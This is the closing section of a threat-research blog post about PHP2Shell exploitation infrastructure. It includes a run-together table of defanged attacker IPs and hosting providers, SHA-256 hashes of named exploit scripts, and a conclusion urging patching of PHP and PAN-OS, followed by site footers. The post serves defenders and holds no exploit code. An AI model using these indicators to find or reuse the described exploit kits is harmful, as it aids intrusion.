IP / hostASNHosting providerCountryRole162.35.99\[.\]94AS19318InterserverUSConfirmed source, honeypot shells15.204.59\[.\]70AS16276OVHUSConfirmed source, honeypot shells2.59.133\[.\]151AS58212dataforest GmbHDEConfirmed source, GreyNoise208.115.245\[.\]98:8088AS46475Limestone NetworksUSStaging cluster208.115.245\[.\]99:8088AS46475Limestone NetworksUSStaging cluster208.115.245\[.\]102:8088AS46475Limestone NetworksUSStaging cluster185.242.106\[.\]140:8000AS42532SIA VEESPLVOperational toolkit45.39.190\[.\]176:8000AS211273Cloud Software FZCOHKDev/build box, Moodle victim130.94.67\[.\]235:80,8080AS154177Light Node LimitedJPPAN-OS repackage45.83.180\[.\]113:19001AS62005BlueVPSEEIoC/kit tracker15.204.59\[.\]70:81AS16276OVHUSPost-exploitation staging162.35.99\[.\]94:8090AS19318InterserverUSMetabase/H2, separate exploit85.121.179\[.\]129AS48753AlexHost SRLMDExploit-development host; lab info-leak working34.146.20\[.\]31AS396982Google LLCJPShared 9bie kit, lab RCE38.60.136\[.\]217AS154177Light Node LimitedFRShared 9bie kit, lab RCE96.126.130\[.\]81AS149440EvoxtJPShared 9bie kit (variant), lab RCE101.133.233\[.\]159AS37963Alibaba CloudCNShared 9bie kit plus scanner144.217.161\[.\]236AS16276OVHCAStaging; govt finance targets152.42.245\[.\]8AS14061DigitalOceanSGStaging; commercial targets23.27.25\[.\]75AS149440EvoxtDEStaging; education/commercial130.12.180\[.\]89AS202412OmegatechDEphp2shell attempted, failed; pivoted to other bug45.225.135\[.\]53AS64107RACK SPHERENLSMTP/XXE operator; php2shell scanner onlyFileSHA-256murrez php2shell poc.py535b9e298defd3449ba2b10b9828925d3ce344872dcbd9470c0e8db20f0aae83shared session-LFI exploit (vcript.py / chain_a_session_lfi.py)6f84cc354b785157983efa8f4b674d2e1d6c3331017f29ff8d51bc43668d4b0fsc.py heap RCE2d692ee6dcb41c249c55881897b7dec0550b92963e07fccdb11ad655601977c3python.py scanner66bcbc8c2b9d847a1e976e57972e10eac98e9b894cbf30510bff1e8d63efb81fpanos_rce_poc.py1c93ea48fa7ff886a6d81e44869dd7962309e95d01c1561df362b0b18007a562zr0n README9c15dc5a510bf2e8a16c846e61fa35c50ef733b72d4e47b6e8307498a398443c162.35.99\[.\]94 poc.sql4a1502affa36d106d5374bf02cf777956eef651176ec8964b26ff90f103dd506shared 9bie ASLR-bypass exploit (exploit.py, byte-identical across hosts)c1e81cfbaf7e4cccad7d7f43c1a624b791ba1b7f1d176e224455138604837b4c9bie kit leak tool (aslr_run.py)5e99d6023dce9bb18d845a37fcdbc7ea574fdb20ab8d888ec54c695382d46036## Conclusion

Our investigation identified 616 files matching PHP2Shell-related indicators across indexed open directories, exposing a diverse ecosystem of exploit development, staging infrastructure, and operational tooling. We mapped multiple infrastructure clusters, identified shared exploit code across hosts, and traced how different operators were experimenting with the same vulnerabilities.

We found one exploit kit shared byte-for-byte across four hosts, with operator logs demonstrating successful command execution as www-data in laboratory environments. We also identified a separate PAN-OS-focused implementation at 130.94.67\[.\]235, showing how the vulnerability is being adapted to other products. We also found an operator attempting PHP2Shell against a government target, but its own logs recorded failed execution before the operator moved to a different vulnerability.

The evidence shows operators sharing tools, refining exploit chains, testing vulnerable configurations, and selecting high-value targets. It also shows that exploitation is highly dependent on the target environment, and that a working laboratory exploit does not automatically translate into reliable RCE on arbitrary production systems. Against a uniform stack like PAN-OS management, it translated into confirmed root on internet-facing firewalls.

For defenders, that makes the response the boring one, and the right one: patch to a supported PHP build, patch or restrict PAN-OS management interfaces, and keep eyes on internet-facing PHP. On the open web the mass wave has not arrived. Against PAN-OS it already has. The behavioral signatures above are enough to catch attempts today.

We will keep tracking this infrastructure as it moves, and our open-directory data is usually where a real shift surfaces first. You can follow the same hosts in [AttackCapture™](<https://hunt.io/features/attackcapture>), or [book a walkthrough](<https://hunt.io/get-started>) to see how we map them.

Related Posts

Related Posts

Related Posts

[Threat Research](<https://hunt.io/blog/php2shell-cve-2026-109618-109619-open-directories>)Oct 22, 2026

•

14

min read

### [Hunting Leaked PHP2Shell RCE Across Open Directories (CVE-2026-109618, CVE-2026-109619)](<https://hunt.io/blog/php2shell-cve-2026-109618-109619-open-directories>)

[Read Article](<https://hunt.io/blog/php2shell-cve-2026-109618-109619-open-directories>)Threat Research

[Threat Research](<https://hunt.io/blog/transparency-of-attacker-tooling>)Aug 17, 2023

•

4

min read

### [Transparency of Attacker Tooling](<https://hunt.io/blog/transparency-of-attacker-tooling>)

[Read Article](<https://hunt.io/blog/transparency-of-attacker-tooling>)Threat Research

[Threat Research](<https://hunt.io/blog/hunting-and-collecting-malware-via-open-directories-part-1>)Feb 1, 2024

•

4

min read

### [The Accidental Malware Repository: Hunting & Collecting Malware Via Open Directories (Part 1)](<https://hunt.io/blog/hunting-and-collecting-malware-via-open-directories-part-1>)

[Read Article](<https://hunt.io/blog/hunting-and-collecting-malware-via-open-directories-part-1>)Threat Research

[Threat Hunting Platform](<https://hunt.io/>)

©2026 Hunt Intelligence, Inc.

Explore

[Product](<https://hunt.io/products>)

[Features](<https://hunt.io/features>)

[OEM Partners](<https://hunt.io/oem>)

[Pricing](<https://hunt.io/pricing>)

[Integrations](<https://hunt.io/integrations>)

Resources

[Blog](<https://hunt.io/blog>)

[Change log](<https://hunt.io/changelog>)

[Support Docs](<https://hunt.io/support>)

[API v3 Docs](<https://a.hunt.io/>)

[Service Status](<https://status.hunt.io/>)

[Malware Families](<https://hunt.io/malware-families>)

[Threat Actors](<https://hunt.io/threat-actors>)

[Glossary](<https://hunt.io/glossary>)

Company

[About Us](<https://hunt.io/about>)

[Use Cases](<https://hunt.io/use-cases>)

[Testimonials](<https://hunt.io/reviews>)

[Branding](<https://hunt.io/logo-and-branding>)

[Contact Us](<https://hunt.io/contact-us>)

[Terms and conditions](<https://hunt.io/terms-of-service>)

[Privacy Policy](<https://hunt.io/privacy-policy>)

[Threat Hunting Platform](<https://hunt.io/>)

©2026 Hunt Intelligence, Inc.

Explore

[Product](<https://hunt.io/products>)

[Features](<https://hunt.io/features>)

[OEM Partners](<https://hunt.io/oem>)

[Pricing](<https://hunt.io/pricing>)

[Integrations](<https://hunt.io/integrations>)

Resources

[Blog](<https://hunt.io/blog>)

[Change log](<https://hunt.io/changelog>)

[Support Docs](<https://hunt.io/support>)

[API v3 Docs](<https://a.hunt.io/>)

[Service Status](<https://status.hunt.io/>)

[Malware Families](<https://hunt.io/malware-families>)

[Threat Actors](<https://hunt.io/threat-actors>)

[Glossary](<https://hunt.io/glossary>)

Company

[About Us](<https://hunt.io/about>)

[Use Cases](<https://hunt.io/use-cases>)

[Testimonials](<https://hunt.io/reviews>)

[Branding](<https://hunt.io/logo-and-branding>)

[Contact Us](<https://hunt.io/contact-us>)

[Terms and conditions](<https://hunt.io/terms-of-service>)

[Privacy Policy](<https://hunt.io/privacy-policy>)

[Threat Hunting Platform](<https://hunt.io/>)

Explore

[Product](<https://hunt.io/products>)

[Features](<https://hunt.io/features>)

[OEM Partners](<https://hunt.io/oem>)

[Pricing](<https://hunt.io/pricing>)

[Integrations](<https://hunt.io/integrations>)

Resources

[Blog](<https://hunt.io/blog>)

[Change log](<https://hunt.io/changelog>)

[Support Docs](<https://hunt.io/support>)

[API v3 Docs](<https://a.hunt.io/>)

[Service Status](<https://status.hunt.io/>)

[Malware Families](<https://hunt.io/malware-families>)

[Threat Actors](<https://hunt.io/threat-actors>)

[Glossary](<https://hunt.io/glossary>)

Company

[About Us](<https://hunt.io/about>)

[Use Cases](<https://hunt.io/use-cases>)

[Testimonials](<https://hunt.io/reviews>)

[Branding](<https://hunt.io/logo-and-branding>)

[Contact Us](<https://hunt.io/contact-us>)

[Terms and conditions](<https://hunt.io/terms-of-service>)

[Privacy Policy](<https://hunt.io/privacy-policy>)

©2025 Hunt Intelligence, Inc.
